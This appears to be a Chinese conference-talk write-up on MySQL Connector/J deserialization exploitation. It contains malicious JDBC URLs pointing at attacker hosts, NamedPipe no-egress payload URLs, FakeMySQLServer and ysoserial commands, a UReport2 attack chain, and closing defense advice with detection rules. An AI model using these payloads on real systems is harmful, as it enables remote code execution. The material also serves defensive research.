
> **关键词**: MySQL JDBC 反序列化, Connector/J 版本演进, 不出网利用, NamedPipe, 8.0.33 新攻击面, ORM 框架利用, UReport2 实战

---

## 议题概述

MySQL JDBC 反序列化漏洞自被发现以来，经历了多个版本的攻防博弈。本议题从历史回顾出发，梳理各版本利用方式的演进与修复，探讨不出网场景下通过 NamedPipe 落地文件的利用技巧，深入剖析 MySQL Connector/J 8.0.33 中仍然存在的反序列化攻击面，演示 ORM 框架（Spring JdbcTemplate、MyBatis）下的利用条件，并以 UReport2 报表引擎为实战案例展示完整攻击链。

**目标受众**: 安全研究员、红队成员、SDL 工程师

---

## 一、MySQL JDBC 反序列化回顾

### 1.1 漏洞起源

MySQL Connector/J 驱动中存在一个 `autoDeserialize` 连接属性，当设置为 `true` 时，驱动会对 ResultSet 中 BLOB/BINARY 类型列的数据自动进行 Java 反序列化。如果攻击者能控制 JDBC URL 指向恶意 MySQL 服务端，服务端返回精心构造的序列化数据，即可触发 RCE。

### 1.2 各版本利用方式演进

| 版本范围 | 利用方式 | 触发阶段 | 关键类/参数 |
|---------|---------|---------|------------|
| 5.1.x | `statementInterceptors` + `ServerStatusDiffInterceptor` | getConnection() | `com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor` |
| 6.x | `statementInterceptors` + `ServerStatusDiffInterceptor` | getConnection() | `com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor` |
| 8.0.x ≤ 8.0.19 | `queryInterceptors=ServerStatusDiffInterceptor` | getConnection() | `com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor` |
| 8.0.x ≤ 8.0.19 | `detectCustomCollations=true` | getConnection() | `NativeSession.getObject()` |
| 8.0.20 ~ 8.0.33+ | ❌ getConnection() 阶段已修复 | — | `getString()` 替代 `getObject()` |
| **8.0.20 ~ 8.0.33+** | **ORM 框架触发** | **executeQuery()** | **应用层 `getObject()` 调用** |

### 1.3 经典利用链（≤ 8.0.19）

在 8.0.19 及之前版本，攻击者只需构造如下 JDBC URL 即可在 `getConnection()` 阶段直接触发 RCE：

```
jdbc:mysql://evil:3306/test?autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
```

**触发原理**：

```java
// ServerStatusDiffInterceptor.java (≤ 8.0.19)
private void populateMapWithSessionStatusValues(Map<String, String> toPopulate) {
    ResultSet rs = stmt.executeQuery("SHOW SESSION STATUS");
    while (rs.next()) {
        toPopulate.put(rs.getObject(1), rs.getObject(2));  // ← 直接调用 getObject()
        //                  ↑ 触发反序列化！
    }
}
```

连接建立时，`ServerStatusDiffInterceptor` 自动执行 `SHOW SESSION STATUS`，并对结果调用 `getObject()`。恶意服务端返回 BLOB 类型的序列化 payload，即触发 `readObject()`。

### 1.4 版本修复历程

```
┌─────────────────────────────────────────────────────────────────────┐
│  MySQL Connector/J 反序列化修复时间线                                 │
├─────────────────────────────────────────────────────────────────────┤
│                                                                     │
│  5.1.x    ──── statementInterceptors 可利用                         │
│    │                                                                │
│  6.x      ──── 包路径变更为 com.mysql.cj.*                          │
│    │                                                                │
│  8.0.7    ──── 参数名改为 queryInterceptors                         │
│    │                                                                │
│  8.0.15   ──── detectCustomCollations 修复                          │
│    │                                                                │
│  8.0.20   ──── ServerStatusDiffInterceptor 改用 getString()         │
│    │            ★ getConnection() 阶段利用被封堵                     │
│    │                                                                │
│  8.0.33   ──── autoDeserialize 仍然存在                             │
│    │            ★ executeQuery() + getObject() 仍可利用              │
│    ▼                                                                │
│  至今      ──── 驱动层面未彻底移除 autoDeserialize 功能               │
│                                                                     │
└─────────────────────────────────────────────────────────────────────┘
```

---

## 二、MySQL 不出网利用 — NamedPipe 落地文件

### 2.1 不出网场景的挑战

在实际红队行动中，目标服务器往往无法访问外部网络，传统的"指向攻击者恶意 MySQL 服务端"方案失效。但 MySQL Connector/J 提供了 `NamedPipeSocketFactory`，允许通过本地命名管道（Named Pipe）文件进行通信，而非 TCP 网络连接。

**核心思路**：将恶意 MySQL 协议流量预先打包为 pcap 文件，上传到目标服务器，然后通过 `namedPipePath` 参数指向该文件，驱动读取文件内容作为 MySQL 协议响应，从而在完全不出网的情况下触发反序列化。

### 2.2 利用原理

```
┌─────────────────────────────────────────────────────────────────────┐
│  不出网利用流程                                                       │
├─────────────────────────────────────────────────────────────────────┤
│                                                                     │
│  攻击者本地                              目标服务器                   │
│    │                                       │                        │
│    │  ① 生成恶意 MySQL 协议流文件            │                        │
│    │     (output.pcap)                     │                        │
│    │                                       │                        │
│    │  ② 上传 output.pcap 到目标服务器        │                        │
│    │  ─────────────────────────────────>   │                        │
│    │     (通过文件上传漏洞/WebShell等)       │                        │
│    │                                       │                        │
│    │  ③ 触发 JDBC 连接                      │                        │
│    │     namedPipePath=output.pcap         │                        │
│    │  ─────────────────────────────────>   │                        │
│    │                                       │  ④ 驱动读取 pcap 文件   │
│    │                                       │     作为 MySQL 响应     │
│    │                                       │  ⑤ 解析 ResultSet       │
│    │                                       │  ⑥ getObject() 触发     │
│    │                                       │     反序列化 → RCE!     │
│    │                                       │                        │
└─────────────────────────────────────────────────────────────────────┘
```

**关键点**：
- 无需目标服务器出网
- 无需启动恶意 MySQL 服务端
- 只需将预生成的协议流文件上传到目标服务器
- 通过 `NamedPipeSocketFactory` 让驱动从本地文件读取 MySQL 协议数据

### 2.3 各版本 JDBC URL

不同版本的 MySQL Connector/J 中，`NamedPipeSocketFactory` 的类路径不同：

#### MySQL Connector/J 5.x

```
jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.jdbc.NamedPipeSocketFactory&namedPipePath=output.pcap
```

| 参数 | 值 | 说明 |
|------|---|------|
| `autoDeserialize` | true | 开启自动反序列化 |
| `statementInterceptors` | com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor | 5.x 版本拦截器（触发 getObject） |
| `socketFactory` | com.mysql.jdbc.NamedPipeSocketFactory | 5.x 版本管道工厂类 |
| `namedPipePath` | output.pcap | 恶意协议流文件路径 |
| `user` | mysql | 用户名（可自定义） |
| `useSSL` | false | 禁用 SSL |

#### MySQL Connector/J 6.x

```
jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true&statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.cj.core.io.NamedPipeSocketFactory&namedPipePath=output.pcap
```

| 参数 | 值 | 说明 |
|------|---|------|
| `statementInterceptors` | com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor | 6.x 版本拦截器 |
| `socketFactory` | com.mysql.cj.core.io.NamedPipeSocketFactory | 6.x 版本管道工厂类 |

#### MySQL Connector/J 8.x（≤ 8.0.19）

```
jdbc:mysql://xxx/test?&maxAllowedPacket=74996390&autoDeserialize=true&queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.cj.protocol.NamedPipeSocketFactory&namedPipePath=output.pcap
```

| 参数 | 值 | 说明 |
|------|---|------|
| `maxAllowedPacket` | 74996390 | 允许大 payload 传输（~71MB） |
| `queryInterceptors` | com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor | 8.x 版本参数名变更 |
| `socketFactory` | com.mysql.cj.protocol.NamedPipeSocketFactory | 8.x 版本管道工厂类 |

### 2.4 版本差异对比

| 版本 | 拦截器参数名 | 拦截器类路径 | SocketFactory 类路径 | getConnection 触发 |
|------|------------|------------|---------------------|:-:|
| 5.x | `statementInterceptors` | `com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor` | `com.mysql.jdbc.NamedPipeSocketFactory` | ✅ |
| 6.x | `statementInterceptors` | `com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor` | `com.mysql.cj.core.io.NamedPipeSocketFactory` | ✅ |
| 8.x (≤8.0.19) | `queryInterceptors` | `com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor` | `com.mysql.cj.protocol.NamedPipeSocketFactory` | ✅ |
| 8.x (≥8.0.20) | `queryInterceptors` | 同上（但改用 getString） | `com.mysql.cj.protocol.NamedPipeSocketFactory` | ❌ |

### 2.5 恶意 Pipe 文件生成

恶意 pcap 文件本质上是一个完整的 MySQL 服务端协议响应流，包含：

```
┌──────────────────────────────────────────────────────┐
│  output.pcap 文件结构（MySQL 协议流）                  │
├──────────────────────────────────────────────────────┤
│                                                      │
│  [1] Server Greeting (握手包)                         │
│      - protocol_version: 10                          │
│      - server_version: "5.7.99"                      │
│      - auth_plugin: mysql_native_password            │
│                                                      │
│  [2] Auth OK (认证成功响应)                           │
│      - 0x00 OK packet                               │
│                                                      │
│  [3] 初始化查询响应                                   │
│      - SET NAMES / SET character_set 等响应           │
│      - SELECT @@session.* 系统变量响应                │
│                                                      │
│  [4] SHOW SESSION STATUS 响应 (触发反序列化)          │
│      - Column Definition: type=BLOB, charset=binary  │
│      - Row Data: 0xACED + 序列化 payload             │
│                                                      │
└──────────────────────────────────────────────────────┘
```

**生成方式**：使用恶意 MySQL 服务端工具，将协议交互过程录制为文件：

```bash
# 使用 FakeMySQLServer 生成 pipe 文件
java FakeMySQLServer -c "calc.exe" --dump-pipe output.pcap

# 或使用 ysoserial payload
java -jar ysoserial.jar CommonsCollections6 'calc.exe' > payload.bin
java FakeMySQLServer --payload-file payload.bin --dump-pipe output.pcap
```

### 2.6 完整攻击步骤

```bash
# Step 1: 攻击者本地生成恶意 pipe 文件
java FakeMySQLServer -c "whoami > /tmp/pwned.txt" --dump-pipe output.pcap

# Step 2: 将 output.pcap 上传到目标服务器
# （通过文件上传漏洞、WebShell、可写目录等方式）
curl -F "file=@output.pcap" http://target/upload

# Step 3: 构造 JDBC URL 触发
# MySQL 5.x:
# jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true
#   &statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor
#   &user=mysql&socketFactory=com.mysql.jdbc.NamedPipeSocketFactory
#   &namedPipePath=/tmp/output.pcap

# MySQL 6.x:
# jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true
#   &statementInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
#   &user=mysql&socketFactory=com.mysql.cj.core.io.NamedPipeSocketFactory
#   &namedPipePath=/tmp/output.pcap

# MySQL 8.x (≤8.0.19):
# jdbc:mysql://xxx/test?&maxAllowedPacket=74996390&autoDeserialize=true
#   &queryInterceptors=com.mysql.cj.jdbc.interceptors.ServerStatusDiffInterceptor
#   &user=mysql&socketFactory=com.mysql.cj.protocol.NamedPipeSocketFactory
#   &namedPipePath=/tmp/output.pcap
```

### 2.7 不出网利用优势

| 对比项 | 传统恶意服务端方案 | NamedPipe 落地文件方案 |
|--------|:-:|:-:|
| 需要目标出网 | ✅ | ❌ |
| 需要启动服务端 | ✅ | ❌ |
| 需要文件上传能力 | ❌ | ✅ |
| 触发阶段 | getConnection/executeQuery | getConnection |
| 适用版本 | 所有版本 | 5.x/6.x/8.x(≤8.0.19) |
| 隐蔽性 | 低（外连流量） | 高（纯本地操作） |

---

## 三、MySQL 8.0.33 — 仍存在的反序列化攻击面

### 3.1 核心触发点：`ResultSetImpl.getObject()`

尽管 8.0.20 修复了 `getConnection()` 阶段的自动触发，但 `autoDeserialize` 功能本身并未被移除。在 8.0.33 中，`ResultSetImpl.getObject()` 仍然包含裸反序列化逻辑：

```java
// com/mysql/cj/jdbc/result/ResultSetImpl.java (8.0.33)
// 第 1229-1247 行

case BINARY:
case VARBINARY:
case TINYBLOB:
case MEDIUMBLOB:
case LONGBLOB:
case BLOB:
    if (field.isBinary() || field.isBlob()) {
        byte[] data = getBytes(columnIndex);
        if (this.connection.getPropertySet()
                .getBooleanProperty(PropertyKey.autoDeserialize).getValue()) {
            Object obj = data;
            if ((data != null) && (data.length >= 2)) {
                if ((data[0] == -84) && (data[1] == -19)) {  // 0xACED 魔数
                    // Serialized object?
                    ByteArrayInputStream bytesIn = new ByteArrayInputStream(data);
                    ObjectInputStream objIn = new ObjectInputStream(bytesIn);
                    obj = objIn.readObject();  // ★ 裸反序列化！无任何过滤
                }
            }
            return obj;
        }
    }
```

**关键发现**：
- **无 ObjectInputFilter**：直接 `new ObjectInputStream().readObject()`，没有 JEP 290 过滤
- **无白名单/黑名单**：任何可序列化的类都能被实例化
- **触发条件极简**：仅需 `autoDeserialize=true` + 数据以 `0xACED` 开头

### 3.2 8.0.33 中被封堵的路径

```java
// ServerStatusDiffInterceptor.java (8.0.33)
private void populateMapWithSessionStatusValues(Map<String, String> toPopulate) {
    try (ResultSet rs = stmt.executeQuery("SHOW SESSION STATUS")) {
        while (rs.next()) {
            // 8.0.19 之前: toPopulate.put(rs.getObject(1), rs.getObject(2));  ← 触发反序列化
            toPopulate.put(rs.getString(1), rs.getString(2));  // ← 8.0.33: 不触发
        }
    }
}
```

### 3.3 8.0.33 的新攻击模型

既然驱动内部不再自动调用 `getObject()`，那么谁来调用？答案是：**ORM 框架**。

```
┌─────────────────────────────────────────────────────────────────────┐
│  MySQL 8.0.33 反序列化攻击模型                                       │
├─────────────────────────────────────────────────────────────────────┤
│                                                                     │
│  攻击者                    目标应用                    恶意MySQL      │
│    │                         │                          │           │
│    │  ① 控制JDBC URL         │                          │           │
│    │  (SSRF/配置注入/        │                          │           │
│    │   Nacos投毒)            │                          │           │
│    │ ─────────────────────> │                          │           │
│    │                         │  ② getConnection()       │           │
│    │                         │ ──────────────────────> │           │
│    │                         │  ③ 认证成功              │           │
│    │                         │ <────────────────────── │           │
│    │                         │  ④ executeQuery(SQL)     │           │
│    │                         │ ──────────────────────> │           │
│    │                         │  ⑤ 返回 BLOB 列         │           │
│    │                         │     (0xACED + payload)   │           │
│    │                         │ <────────────────────── │           │
│    │                         │  ⑥ ORM 调用 getObject() │           │
│    │                         │  ⑦ readObject() → RCE!  │           │
│    │                         │                          │           │
└─────────────────────────────────────────────────────────────────────┘
```

### 3.4 恶意 MySQL 服务端协议实现

恶意服务端的核心是在 ResultSet 响应中构造 BLOB 列，使驱动将其识别为 BLOB 类型：

```java
// 列定义：type=BLOB(0xFC), charset=binary(63), flags=BINARY|BLOB(0x0090)
static byte[] columnDefBlob(String name) {
    ByteArrayOutputStream buf = new ByteArrayOutputStream();
    writeLenEncStr(buf, "def");   // catalog
    writeLenEncStr(buf, "test");  // schema
    writeLenEncStr(buf, "t");     // table
    writeLenEncStr(buf, "t");     // org_table
    writeLenEncStr(buf, name);    // name
    writeLenEncStr(buf, name);    // org_name
    buf.write(0x0C);             // filler
    writeInt2(buf, 63);          // charset = binary  ← 关键
    writeInt4(buf, 65535);       // column_length
    buf.write(0xFC);             // type = BLOB       ← 关键
    writeInt2(buf, 0x0090);      // flags = BINARY(0x80) + BLOB(0x10)  ← 关键
    buf.write(0x00);             // decimals
    writeInt2(buf, 0x00);        // filler
    return buf.toByteArray();
}
```

**三个关键字段确保进入反序列化分支**：
1. `charset = 63 (binary)` → `field.isBinary() = true`
2. `type = 0xFC (BLOB)` → `field.getMysqlType() == BLOB`
3. `flags = 0x0090` → `BINARY(0x80) + BLOB(0x10)`

---

## 四、ORM 框架利用 — 谁在调用 getObject()？

在 MySQL 8.0.33 中，反序列化的触发完全依赖于应用层（ORM 框架）对 `ResultSet.getObject()` 的调用。以下分析两个最主流的框架。

### 4.1 Spring JdbcTemplate 场景

#### 触发链

```
JdbcTemplate.queryForList("SELECT ...")
  → ColumnMapRowMapper.mapRow(rs, rowNum)
    → JdbcUtils.getResultSetValue(rs, index)
      → rs.getObject(index)                    // ★ 触发点
        → ResultSetImpl.getObject(columnIndex)
          → case BLOB + autoDeserialize + 0xACED
            → ObjectInputStream.readObject()   // RCE!
```

#### 关键源码

```java
// org.springframework.jdbc.support.JdbcUtils
public static Object getResultSetValue(ResultSet rs, int index) {
    Object obj = rs.getObject(index);  // ← 直接调用 getObject()
    // ...
    return obj;
}

// org.springframework.jdbc.core.ColumnMapRowMapper
public Map<String, Object> mapRow(ResultSet rs, int rowNum) {
    int columnCount = rsmd.getColumnCount();
    Map<String, Object> mapOfColumnValues = createColumnMap(columnCount);
    for (int i = 1; i <= columnCount; i++) {
        mapOfColumnValues.putIfAbsent(key, 
            JdbcUtils.getResultSetValue(rs, i));  // ← 每列都调用
    }
    return mapOfColumnValues;
}
```

#### 存在利用的写法

| 方法 | 是否触发 | 说明 |
|------|:-:|------|
| `queryForList(sql)` | ✅ | 返回 `List<Map<String,Object>>`，每列调用 `getObject()` |
| `queryForMap(sql)` | ✅ | 同上 |
| `queryForRowSet(sql)` | ✅ | 内部也调用 `getObject()` |
| `queryForObject(sql, String.class)` | ❌ | 使用 `SingleColumnRowMapper` → `getString()` |
| `query(sql, BeanPropertyRowMapper)` | ⚠️ | 取决于属性类型是否为 Object |

#### PoC 核心代码

```java
// JDBC URL 指向恶意 MySQL
String jdbcUrl = "jdbc:mysql://evil:3306/test?autoDeserialize=true";

DruidDataSource dataSource = new DruidDataSource();
dataSource.setUrl(jdbcUrl);
dataSource.setUsername("root");
dataSource.setPassword("anything");

JdbcTemplate jdbcTemplate = new JdbcTemplate(dataSource);

// ★ 执行任意查询即触发 RCE
// 恶意服务端对业务查询返回 BLOB 列 + 序列化 payload
List<Map<String, Object>> result = jdbcTemplate.queryForList("SELECT * FROM users");
```

---

### 4.2 MyBatis 场景

#### 触发链

```
sqlSession.selectList("queryData")
  → DefaultResultSetHandler.getPropertyMappingValue()
    → ObjectTypeHandler.getNullableResult(rs, columnIndex)
      → rs.getObject(columnIndex)              // ★ 触发点
        → ResultSetImpl.getObject(columnIndex)
          → case BLOB + autoDeserialize + 0xACED
            → ObjectInputStream.readObject()   // RCE!
```

#### MyBatis 中触发 `getObject()` 的写法

> ⚠ **实测结论（Connector/J 8.0.33）**：MyBatis 默认路径**不触发**，因为自动映射按列元数据把 BLOB 推断成 `byte[]`，走 `getBytes()` 绕过反序列化。只有显式把结果当作 `java.lang.Object` 时才走 `ObjectTypeHandler → getObject()`。

```java
// 写法1（可触发）: resultType="Object"，SQL 仅返回单列
// 需显式注册 ObjectTypeHandler（或配置文件中声明 typeHandler）
@Select("SELECT * FROM data")  // 实际 SQL 应为单列
Object queryOne();

// 写法2（可触发）: 实体含 Object 字段 + 显式注册 ObjectTypeHandler
public class DataEntity {
    private Object payload;
}
// 关键：必须 cfg.getTypeHandlerRegistry().register(Object.class, new ObjectTypeHandler());
// 否则自动映射仍按列类型推断为 byte[]，不触发
```

#### TypeHandler 调用链（仅当显式使用 ObjectTypeHandler 时）

```java
// org.apache.ibatis.type.ObjectTypeHandler
public class ObjectTypeHandler extends BaseTypeHandler<Object> {
    @Override
    public Object getNullableResult(ResultSet rs, int columnIndex) {
        return rs.getObject(columnIndex);  // ← 直接调用！
    }
}
```

**MyBatis 真正走 `ObjectTypeHandler` 的条件**：
1. `resultType="java.lang.Object"`（单列查询）且已注册 `ObjectTypeHandler`
2. 实体类 `Object`/`Serializable` 属性 + 显式注册 `ObjectTypeHandler`

**以下写法不触发（已被实测推翻）**：
- `resultType="java.util.Map"` / `selectMaps()` / `@MapKey`：Map 泛型 value 运行时被擦除，MyBatis 按列 `getColumnClassName()` 推断为 `byte[]` → `getBytes()`
- 实体类 `Object` 属性（未注册 `ObjectTypeHandler`）：自动映射走 `UnknownTypeHandler` → 推断为 `byte[]`

#### 不会触发的写法

```java
// 安全：实体类属性全部为明确类型
public class SysUser {
    private Long id;        // LongTypeHandler → getLong()
    private String name;    // StringTypeHandler → getString()
    private Date createTime; // DateTypeHandler → getTimestamp()
    // 所有属性都有对应的 TypeHandler，不会走 ObjectTypeHandler
}

@Select("SELECT * FROM sys_user")
List<SysUser> selectAll();  // ← 不触发

// 安全：resultType="map" 也不触发（BLOB 列被推断为 byte[]）
@Select("SELECT * FROM data")
List<Map<String, Object>> queryAll();  // ← 不触发，实测 valueClass=[B
```

---

### 4.3 Druid 连接池的角色

Druid 在整个利用链中是**透明传递**的，不会阻止也不会主动触发反序列化：

```java
// com.alibaba.druid.pool.DruidPooledResultSet
public Object getObject(int columnIndex) throws SQLException {
    return this.rs.getObject(columnIndex);  // 直接代理，无任何过滤
}
```

---

### 4.4 ORM 框架利用条件总结

```
┌─────────────────────────────────────────────────────────────────────┐
│  ORM 框架触发 getObject() 的条件                                     │
├─────────────────────────────────────────────────────────────────────┤
│                                                                     │
│  Spring JdbcTemplate:                                               │
│    ✅ queryForList()     → ColumnMapRowMapper → getObject()         │
│    ✅ queryForMap()      → ColumnMapRowMapper → getObject()         │
│    ✅ queryForRowSet()   → getObject()                              │
│    ❌ query(RowMapper)   → 取决于 RowMapper 实现                    │
│                                                                     │
│  MyBatis:                                                           │
│    ✅ resultType="Object"(单列+注册handler) → ObjectTypeHandler →   │
│       getObject()                                                   │
│    ✅ Object 属性 + 显式注册 ObjectTypeHandler → getObject()        │
│    ❌ resultType="map"  → 推断 byte[] → getBytes()（不触发）        │
│    ❌ selectMaps()      → 推断 byte[] → getBytes()（不触发）        │
│    ❌ Object 属性(默认) → UnknownTypeHandler → getBytes()（不触发） │
│    ❌ 明确类型实体类    → 对应 TypeHandler → getString()/getLong()  │
│                                                                     │
│  MyBatis-Plus:                                                      │
│    ❌ selectMaps()       → 推断 byte[] → getBytes()（不触发）       │
│    ❌ selectList()       → 取决于实体类属性类型                      │
│                                                                     │
└─────────────────────────────────────────────────────────────────────┘
```

---

## 五、实战案例 — UReport2 报表引擎

### 5.1 为什么选择 UReport2？

UReport2 是一款开源的 Java 报表引擎，广泛应用于企业内部系统。它完美满足了 MySQL 8.0.33 反序列化利用的所有条件：

| 条件 | UReport2 满足情况 |
|------|-----------------|
| 可控 JDBC URL | ✅ 设计器允许动态添加数据源 |
| 使用 queryForList() | ✅ 内部使用 NamedParameterJdbcTemplate |
| 调用 getObject() | ✅ ColumnMapRowMapper 自动调用 |
| classpath 有 gadget | ✅ 依赖 commons-beanutils（CB1 链） |
| 无认证访问 | ✅ 设计器默认无访问控制 |

### 5.2 攻击面分析

```
┌─────────────────────────────────────────────────────────────────┐
│  UReport2 攻击面                                                 │
├─────────────────────────────────────────────────────────────────┤
│                                                                 │
│  ① 设计器 Web UI                                                │
│     http://target:8080/ureport/designer                         │
│     → 添加 JDBC 数据源（可指定任意 JDBC URL）                     │
│                                                                 │
│  ② previewData API                                              │
│     POST /ureport/designer/loadData                             │
│     → 从 HTTP 参数获取 driver/url/user/pass                     │
│     → 直接创建连接并执行 SQL                                     │
│                                                                 │
│  ③ 报表渲染                                                     │
│     → 使用已配置的数据源执行 SQL                                  │
│     → queryForList() → getObject() → 反序列化                   │
│                                                                 │
└─────────────────────────────────────────────────────────────────┘
```

### 5.3 UReport2 内部调用链

```java
// com.bstek.ureport.definition.dataset.SqlDatasetDefinition#buildDataset()
NamedParameterJdbcTemplate jdbcTemplate = new NamedParameterJdbcTemplate(dataSource);
List<Map<String, Object>> list = jdbcTemplate.queryForList(sql, params);
//                                            ↑ 触发 ColumnMapRowMapper → getObject()

// com.bstek.ureport.console.designer.DatasourceServletAction#previewData()
Connection conn = buildConnection(request);  // 从 HTTP 参数获取连接信息
NamedParameterJdbcTemplate template = new NamedParameterJdbcTemplate(dataSource);
List<Map<String, Object>> list = template.queryForList(sql, params);
//                                                     ↑ 触发反序列化
```

### 5.4 完整攻击流程

```mermaid
sequenceDiagram
    participant Attacker as 攻击者
    participant FakeMySQL as 恶意MySQL服务端
    participant UReport2 as UReport2 (目标)

    Note over Attacker: Step 1: 启动恶意MySQL服务端
    Attacker->>FakeMySQL: 启动 (端口3307)<br/>加载序列化payload

    Note over Attacker: Step 2: 通过设计器配置数据源
    Attacker->>UReport2: 打开设计器<br/>http://target:8080/ureport/designer
    Attacker->>UReport2: 添加JDBC数据源<br/>URL: jdbc:mysql://attacker:3307/test?autoDeserialize=true

    Note over Attacker: Step 3: 触发查询
    Attacker->>UReport2: 添加数据集<br/>SQL: SELECT * FROM users
    Attacker->>UReport2: 点击"预览数据"

    Note over UReport2: Step 4: 内部执行
    UReport2->>FakeMySQL: getConnection()
    FakeMySQL-->>UReport2: 认证成功
    UReport2->>FakeMySQL: executeQuery("SELECT * FROM users")
    FakeMySQL-->>UReport2: ResultSet (BLOB列 + 0xACED payload)

    Note over UReport2: Step 5: 触发反序列化
    UReport2->>UReport2: queryForList()<br/>→ ColumnMapRowMapper<br/>→ getObject()<br/>→ readObject()
    
    Note over UReport2: ★ RCE 成功！
```

### 5.5 恶意 MySQL 服务端使用

```bash
# 方式1: 指定命令（内置 CB1 gadget 自动生成）
java FakeMySQLServer -c "bash -c {echo,aWQ=}|{base64,-d}|bash"

# 方式2: 使用 ysoserial 生成 payload，传入 base64
java -jar ysoserial.jar CommonsCollections6 'cmd' | base64 | tr -d '\n'
java FakeMySQLServer -b <base64_payload>

# 方式3: 指定端口
java FakeMySQLServer -c "touch /tmp/pwned" -p 13307
```

**UReport2 中配置的 JDBC URL**：
```
jdbc:mysql://attacker-ip:3307/test?autoDeserialize=true
```

### 5.6 利用条件总结

| 条件 | 说明 |
|------|------|
| UReport2 设计器可访问 | 默认路径 `/ureport/designer`，通常无认证 |
| 网络可达 | 目标服务器能连接到攻击者的恶意 MySQL |
| classpath 有 gadget | UReport2 依赖 commons-beanutils（CB1 链可用） |
| MySQL 驱动版本 | 任意版本均可（只要 `autoDeserialize` 参数存在） |

---

## 六、Gadget 链选择

### 6.1 CommonsBeanutils1（推荐）

**依赖**: `commons-beanutils:1.9.x` + `javassist`

```
PriorityQueue.readObject()
  → BeanComparator.compare()
    → PropertyUtils.getProperty(obj, "outputProperties")
      → TemplatesImpl.getOutputProperties()
        → TemplatesImpl.newTransformer()
          → TemplatesImpl.getTransletInstance()
            → defineClass() + newInstance()
              → EvilTranslet.<clinit>()
                → Runtime.exec()  ★ RCE
```

**优势**：
- UReport2 自带 `commons-beanutils` 依赖
- 不依赖 JDK 内部类版本
- payload 体积小（~2KB）

### 6.2 其他可用 Gadget

| Gadget | 依赖 | 适用场景 |
|--------|------|---------|
| CB1 | commons-beanutils | UReport2 ✅ |
| CC6 | commons-collections 3.x | 老版本应用 |
| CC2 | commons-collections 4.x | 新版本应用 |
| Groovy1 | groovy | Spring Boot 应用 |
| Spring1 | spring-core + spring-beans | Spring 应用 |

---

## 七、防御建议

### 7.1 驱动层面

```properties
# 禁用 autoDeserialize（默认已禁用，确保不被开启）
autoDeserialize=false

# 禁用危险的 URL 参数
allowLoadLocalInfile=false
allowUrlInLocalInfile=false
```

### 7.2 应用层面

1. **JDBC URL 白名单**：限制可配置的 JDBC URL，禁止包含 `autoDeserialize`、`namedPipePath`
2. **网络隔离**：应用服务器不应能连接到外部 MySQL
3. **UReport2 设计器认证**：为 `/ureport/designer` 添加访问控制
4. **依赖升级**：移除不必要的 gadget 依赖（commons-beanutils 等）
5. **文件上传限制**：限制可上传文件类型，防止恶意 pipe 文件落地

### 7.3 WAF/RASP 层面

```
# 检测规则：JDBC URL 中的危险参数
autoDeserialize\s*=\s*true
allowLoadLocalInfile\s*=\s*true
queryInterceptors\s*=.*ServerStatusDiffInterceptor
namedPipePath\s*=
socketFactory\s*=.*NamedPipeSocketFactory
```

## 八、总结

### 核心观点

1. **MySQL JDBC 反序列化是一个持续演进的攻击面**：从 5.1.x 到 8.0.33，利用方式不断变化但威胁始终存在
2. **NamedPipe 落地文件实现不出网利用**：通过上传恶意 MySQL 协议流文件 + `NamedPipeSocketFactory`，无需目标出网即可在 `getConnection()` 阶段触发 RCE
3. **8.0.20 的修复只是"半修复"**：封堵了 `getConnection()` 阶段的自动触发，但 `autoDeserialize` 功能本身未被移除
4. **ORM 框架成为新的触发器，但能力不对等**：Spring JDBC 的 `ColumnMapRowMapper`（`queryForList`/`queryForMap`）无条件调用 `getObject()`；MyBatis 默认把 BLOB 当 `byte[]` 走 `getBytes()`，仅在单列 `resultType="Object"` 或实体 `Object` 字段显式注册 `ObjectTypeHandler` 时才调用 `getObject()`；Hibernate 默认同样走 `getBytes()`/`getBlob()` 不触发
5. **UReport2 是典型的受影响应用**：设计器无认证 + 可配置任意 JDBC URL + 内部使用 `queryForList()` = 完美攻击链
6. **攻击面广泛**：任何允许用户配置数据源的应用（报表系统、数据平台、低代码平台）都可能受影响

### 影响范围

- 所有使用 MySQL Connector/J 且开启 `autoDeserialize=true` 的 Java 应用
- 所有允许动态配置 JDBC URL 的系统（UReport2、JasperReports、各类数据平台）
- 配置中心投毒场景（Nacos、Apollo、Spring Cloud Config）

---

## 附录

### A. JDBC URL 攻击参数速查

| 参数 | 攻击类型 | 需要恶意服务端 | 触发阶段 |
|------|---------|:-:|---------|
| `autoDeserialize=true` + `namedPipePath` | 反序列化 RCE（不出网） | ❌ | getConnection (≤8.0.19) |
| `autoDeserialize=true` + 恶意服务端 | 反序列化 RCE | ✅ | executeQuery + getObject() |
| `autoDeserialize=true` + `queryInterceptors=ServerStatusDiffInterceptor` | 反序列化 RCE | ✅ | getConnection (≤8.0.19) |
| `allowLoadLocalInfile=true` | 任意文件读取 | ✅ | getConnection |
| `socketFactory=evil.Class` | 类加载 | ❌ | getConnection |
| `propertiesTransform=evil.Class` | 类加载 | ❌ | URL解析 |
| `connectionLifecycleInterceptors=evil.Class` | 类加载 | ❌ | 连接初始化 |

### B. 各版本不出网 JDBC URL 速查

```
# MySQL 5.x
jdbc:mysql://xxx/test?useSSL=false&autoDeserialize=true&statementInterceptors=com.mysql.jdbc.interceptors.ServerStatusDiffInterceptor&user=mysql&socketFactory=com.mysql.jdbc.NamedPipeSocketFactory&namedPipePath=output.pcap

# MySQL 6.x
